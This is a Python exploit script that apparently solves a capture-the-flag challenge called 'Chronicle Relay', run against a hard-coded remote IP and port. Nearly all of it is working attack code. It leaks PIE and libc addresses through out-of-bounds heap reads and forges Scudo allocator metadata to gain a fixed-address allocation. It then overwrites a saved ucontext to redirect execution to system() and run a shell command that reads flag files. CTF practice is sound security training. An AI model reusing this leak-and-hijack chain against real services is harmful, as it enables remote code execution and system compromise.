#!/usr/bin/env python3
"""Chronicle Relay CTF exploit (uses the challenge-supplied libc offsets)."""
import argparse, socket, struct, sys, time, re

PROMPT = b'waypoint> '
MAX_ATTEMPTS = 3

class Relay:
    def __init__(self, host, port, timeout=20):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(timeout)
        self.buf = bytearray()
        self.recv_prompt(timeout)

    def recv_prompt(self, timeout=20):
        self.s.settimeout(timeout)
        while True:
            i = self.buf.find(PROMPT)
            if i >= 0:
                out = bytes(self.buf[:i])
                del self.buf[:i + len(PROMPT)]
                return out
            chunk = self.s.recv(65536)
            if not chunk:
                raise ConnectionError('relay closed before prompt')
            self.buf.extend(chunk)

    def recv_prompts(self, n, timeout=90):
        self.s.settimeout(timeout)
        while self.buf.count(PROMPT) < n:
            chunk = self.s.recv(65536)
            if not chunk:
                raise ConnectionError('relay closed during scan')
            self.buf.extend(chunk)
        raw = bytes(self.buf)
        # Preserve any unexpected bytes after the final prompt.
        pos = 0
        for _ in range(n):
            pos = raw.find(PROMPT, pos) + len(PROMPT)
        out = raw[:pos]
        self.buf = bytearray(raw[pos:])
        return out

    def cmd(self, text, timeout=20):
        self.s.sendall(text.encode() + b'\n')
        return self.recv_prompt(timeout)

    def raw_cmd(self, text, data, timeout=20):
        self.s.sendall(text.encode() + b'\n')
        self.s.sendall(data)
        return self.recv_prompt(timeout)

    def close(self):
        try: self.s.close()
        except Exception: pass


def find_leak(blob):
    pos = 0
    while True:
        m = blob.find(b'LINK!!', pos)
        if m < 0:
            return None
        pos = m + 1
        if len(blob) < m + 32:
            continue
        self_ptr, callback, write_ptr = struct.unpack_from('<QQQ', blob, m + 8)
        pie = callback - 0x28e0
        libc = write_ptr - 0x11c7f0
        # These offsets are from the exact challenge executable/libc supplied.
        if (pie & 0xfff) == 0 and (libc & 0xfff) == 0:
            return self_ptr, callback, write_ptr, pie, libc
    

def exploit_once(host, port, attempt):
    r = Relay(host, port)
    try:
        print(f'[+] Connected (attempt {attempt})')
        a = r.cmd('assign relay')
        if b'assigned' not in a:
            raise RuntimeError('assign failed: ' + repr(a[-120:]))

        # 1 channel + 254 small objects = 255 manifest entries; reserve gets id 255.
        r.s.sendall(b''.join(b'register 128\n' for _ in range(254)))
        regs = r.recv_prompts(254, 60)
        if regs.count(b'registered') != 254:
            raise RuntimeError('not all scan objects registered')
        print('[+] Allocated 254 scan objects')

        # Read one preceding 0x80-byte chunk per object. Larger audit windows
        # often cross unmapped pages and are zeroed by the target.
        r.s.sendall(b''.join(f'audit {i} -128 128\n'.encode() for i in range(1, 255)))
        scans = r.recv_prompts(254, 90)
        leak = find_leak(scans)
        if not leak:
            raise RuntimeError('LINK!! not found in this heap layout')
        self_ptr, callback, write_ptr, pie, libc = leak
        print(f'[+] PIE  = {pie:#x}')
        print(f'[+] libc = {libc:#x}')

        # Scudo secondary block: MapBase and MapSize live at user-0x30.
        # For malloc(0x20000), the map size is 0x21000 and user = MapBase+0x1000.
        reserve = r.cmd('reserve 131072')
        if b'reserved 0x00000000000000ff' not in reserve:
            raise RuntimeError('reserve did not receive expected id 255: ' + repr(reserve[-160:]))
        fake_map_base = pie + 0xb000  # relay_workspace
        calibrate_data = struct.pack('<QQ', fake_map_base, 0x21000)
        out = r.raw_cmd('calibrate 255 -48 16', calibrate_data)
        if b'updated' not in out:
            raise RuntimeError('calibrate failed: ' + repr(out[-160:]))
        print('[+] Forged Scudo secondary-allocation metadata')

        out = r.cmd('release 255')
        if b'released' not in out:
            raise RuntimeError('release failed: ' + repr(out[-160:]))
        r.cmd('bookmark')

        target = pie + 0xc000  # relay_workspace + 0x1000
        context = target + 0x10
        # Preserve getcontext's fpregs pointer, signal mask, and MXCSR by only
        # overwriting the first 0xc0 bytes of the bookmarked ucontext.
        payload = bytearray(0xc0)
        struct.pack_into('<Q', payload, 0, context)
        command = b'cat /app/flag.txt /flag.txt 2>/dev/null\0'  # exactly 40 bytes
        payload[0x10:0x10 + len(command)] = command
        struct.pack_into('<Q', payload, 0x10 + 0x68, context)       # RDI = command
        struct.pack_into('<Q', payload, 0x10 + 0xa0, target + 0xf08) # aligned RSP
        struct.pack_into('<Q', payload, 0x10 + 0xa8, libc + 0x58750) # RIP = system

        out = r.raw_cmd('upload 192', bytes(payload))
        if b'uploaded' not in out:
            raise RuntimeError('upload failed: ' + repr(out[-160:]))
        out = r.cmd('align 131072')
        if b'aligned' not in out:
            raise RuntimeError('fixed-address allocation failed: ' + repr(out[-200:]))
        print('[+] Workspace populated; triggering wake')

        r.s.sendall(b'wake\n')
        r.s.settimeout(5)
        collected = bytearray(r.buf)
        r.buf.clear()
        deadline = time.time() + 5
        while time.time() < deadline:
            try:
                chunk = r.s.recv(65536)
                if not chunk:
                    break
                collected.extend(chunk)
            except socket.timeout:
                break
        return bytes(collected)
    finally:
        r.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('host', nargs='?', default='136.71.32.116')
    ap.add_argument('port', nargs='?', type=int, default=6026)
    args = ap.parse_args()
    for attempt in range(1, MAX_ATTEMPTS + 1):
        try:
            output = exploit_once(args.host, args.port, attempt)
            text = output.decode('latin1', 'replace')
            print('\n[+] Remote output:')
            print(text)
            if b'flag{' in output.lower() or b'ctf{' in output.lower():
                return 0
            if output.strip():
                print('[!] Got output, but no obvious flag marker. Check the text above.')
                return 0
        except Exception as e:
            print(f'[-] Attempt {attempt} failed: {e}')
    return 1

if __name__ == '__main__':
    sys.exit(main())
